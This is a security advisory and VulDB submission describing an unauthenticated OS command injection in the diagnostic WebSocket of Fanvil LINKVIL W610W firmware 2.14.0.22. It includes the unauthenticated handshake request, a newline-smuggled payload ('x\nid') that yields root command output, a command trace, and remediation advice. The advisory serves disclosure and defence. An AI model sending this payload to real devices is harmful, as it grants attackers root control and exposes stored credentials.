# [CVE-TBD] Fanvil LINKVIL W610W 2.14.0.22 Unauthenticated OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: Fanvil
- Product: W610W (LINKVIL W610W)
- Version or Commit: 2.14.0.22 (2024-01-23)
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/fanvil-w610w/01-websocket-diagnostic-command-injection
- Description:

```
An OS command injection vulnerability was discovered in Fanvil LINKVIL W610W firmware 2.14.0.22. The Rapid Logic HTTP server embedded in /usr/sbin/XGUI exposes the diagnostic WebSocket resources /Ping and /Traceroute without any authentication: a GET request with the WebSocket upgrade headers is answered with HTTP/1.1 101 Switching Protocols even when no cookie, credential or session is supplied. The first text frame is used as the destination address of a diagnostic shell command. The address passes a URL-authority validation routine that accepts the newline byte (0x0A); the unchecked string is then formatted with snprintf into "traceroute %s " or "ping %s " and executed through popen(), i.e. /bin/sh -c. A newline in the frame therefore terminates the intended diagnostic command and every following line is executed by the shell. Reproduction: open an unauthenticated WebSocket to ws://<host>/Traceroute and send the text frame "x\nid"; the device returns the output "uid=0(root) gid=0(root) groups=0(root)" through the WebSocket. The XGUI process is started as root by /customer/x_app_init.sh at boot, so the injected commands run with root privileges. Any host that can reach the management port of the device obtains root command execution with a single unauthenticated request, without user interaction or configuration changes. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# CVE-TBD: Unauthenticated Command Injection in the Fanvil LINKVIL W610W Diagnostic WebSocket (/Traceroute, /Ping)

## Summary

The W610W management service is the Rapid Logic HTTP server linked into
`/usr/sbin/XGUI` (TCP/80). It registers four WebSocket resources -
`/echo`, `/log`, `/Ping`, `/Traceroute` - and completes the handshake for
all of them without checking a session, cookie or `Authorization` header.
For `/Ping` and `/Traceroute` the first client text frame is treated as
the destination address of a shell command and is executed through
`popen()`. The address is validated by a URL-authority parser that accepts
the newline byte `0x0A`; the value is then placed in
`"traceroute %s "` / `"ping %s "` and handed to `/bin/sh -c`. A newline in
the frame terminates the intended command line and lets the attacker run
arbitrary commands as root.

## Affected Product and Firmware

- Vendor: Fanvil
- Product: W610W (sold as LINKVIL W610W)
- Firmware: 2.14.0.22 (build `w610w-linkvil-release-ff01-9002-2.14.0.22-krnvUT2024-01-23-17.53.53`, 2024-01-23)
- Firmware SHA-256: `d00c73b84080a59d4ea325ea3bed1d3e36b8b1571e8c318b0a01b3ab2b808cc9`
- Vulnerable component: `/usr/sbin/XGUI`, SHA-256 `ca6310f84ae2dd505df32eff0692c1af711b8aac5fdce4b9d0b6d91c1039963f`
- Runtime: ARMv7 hard-float, Linux 4.9.84, glibc 2.30, SigmaStar SoC
- The application is started as root by `/customer/x_app_init.sh`; the
  diagnostic child commands inherit that privilege.

## Vulnerability Type / CWE

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')

## Root Cause

The WebSocket diagnostic handler reads the first line of the client
frame, validates it as a URL authority, builds the command with
`snprintf(buf, 0x30, "traceroute %s ", target)` (the ping resource uses
`"ping %s "`), and calls `popen(buf, "r")`, which executes
`/bin/sh -c buf`. The validator does not reject `0x0A`, so the byte is
copied into the command string. The shell interprets the newline as the
end of the `traceroute` command and executes everything after it.

Runtime evidence from the rehosted firmware, using an instrumented
`popen()` wrapper that logs the command string and still executes it
through `/bin/sh -c`:

```
POPEN traceroute x
id
EXECVE /usr/bin/traceroute
EXECVE /usr/bin/id
```

The WebSocket frame payload is `x\nid`; the validator accepts `x` as the
authority, the newline terminates the traceroute command, and `id` runs as
a second shell command.

## Vulnerable Component / Function / Call Chain

```
TCP :80 (0.0.0.0 and ::)
  -> XGUI Rapid Logic HTTP server
     -> WebSocket upgrade on /Traceroute or /Ping (no authentication check)
     -> websocketHandlerDataPacket()
        -> URL-authority validation (accepts 0x0A)
        -> snprintf(buf, 0x30, "traceroute %s ", target)
        -> popen(buf, "r")  ->  /bin/sh -c  ->  root shell command
```

## Authentication Requirements and Attack Conditions

- Authentication required: none.
- The WebSocket upgrade succeeds with no cookie, no `Authorization`
  header and no session; `/cgi-bin/*` requests from the same client are
  answered with `401 Not Authorized` and a Basic challenge.
- Network position: any host that can reach TCP/80 of the device (LAN,
  Wi-Fi client/AP network, or WAN when remote web management is enabled).
- No user interaction, no configuration change and no preconditions on
  the factory-default configuration.
- The XGUI process runs as root, so injected commands execute as root.

## Proof of Concept and Reproduction

Target: W610W running 2.14.0.22 with factory-default configuration.
`<host>` is the management address of the device. The script `poc.py` in
this directory performs the full sequence; the manual steps are:

Step 1 - unauthenticated WebSocket handshake (no credentials):

```
GET /Traceroute HTTP/1.1
Host: <host>
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
```

Observed response:

```
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: <digest>
```

Step 2 - send one masked text frame with the payload `x\nid` (the byte
`0x0A` is part of the frame; it is not a WebSocket line terminator).
Observed response frames contain:

```
uid=0(root) gid=0(root) groups=0(root)
```

The same was reproduced three times against the rehosted firmware.
Control: a frame containing the benign target `127.0.0.1` returns the
normal traceroute output and does not execute a second command.

## Observed Results and Evidence

- Handshake: `HTTP/1.1 101 Switching Protocols` without credentials.
- Payload `x\nid`: the device returned `uid=0(root) gid=0(root)
  groups=0(root)`.
- Instrumented command trace: `POPEN traceroute x` followed by `id`,
  `EXECVE /usr/bin/traceroute`, `EXECVE /usr/bin/id`.
- The same injection was also observed on `/Ping`
  (`POPEN ping x` + `id`), consistent with the shared handler code.
- The process runs as root and is not sandboxed; there is no privilege
  drop before `popen()`.

## Security Impact

An unauthenticated attacker with access to the management network can
execute arbitrary shell commands as root on the device. This allows
reading and modifying the complete configuration, extracting SIP and
Wi-Fi credentials, installing persistent implants, opening a reverse or
bind shell, pivoting into the network, or bricking the device. No
credentials, user interaction or configuration change are required.

## CWE and CVSS

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8)

## Related CVEs / Novelty Analysis

- No CVE for Fanvil W610W or LINKVIL W610W was found in NVD, the CVE
  List, GitHub Security Advisories, VulDB or the vendor advisory pages at
  the time of research.
- The same `XGUI` Rapid Logic WebSocket diagnostic subsystem is used by
  other Fanvil products, but every model is a separate product with its
  own firmware release and its own fix; the W610W 2.14.0.22 was verified
  independently (handshake, injection, root command output).
- Team repository entry W610W-F1 covers a stack buffer overflow in the
  WebSocket frame parser of firmware 2.14.0.28 and later (CWE-787); it is
  a different vulnerability class in the same endpoint family and does not
  cover the command injection described here.
- Team repository entry W610W-F2 covers the unauthenticated `/device` RPC
  interface of 2.14.0.22 (CWE-306); it is a different component and a
  different fix.

## Suggested Remediation

- Require an authenticated administrator session for the WebSocket
  handshake and every diagnostic resource.
- Reject control characters (including `0x0A`, `0x0D`, `0x00`) and all
  shell metacharacters in the diagnostic target, and validate the value
  against a strict IP-address/hostname grammar.
- Execute the diagnostic tools with `execv()` and an argument vector
  instead of `popen()` with a shell; never concatenate user input into a
  shell command line.
- Run the management service with a dedicated unprivileged account and
  drop privileges before spawning diagnostic helpers.
- Disable remote diagnostics by default and bind the management server to
  the LAN interface only.

## Disclosure Status

- Reported to the vendor through the coordinated disclosure process; CVE ID requested
  (`CVE-TBD`).
- This directory is the public advisory.
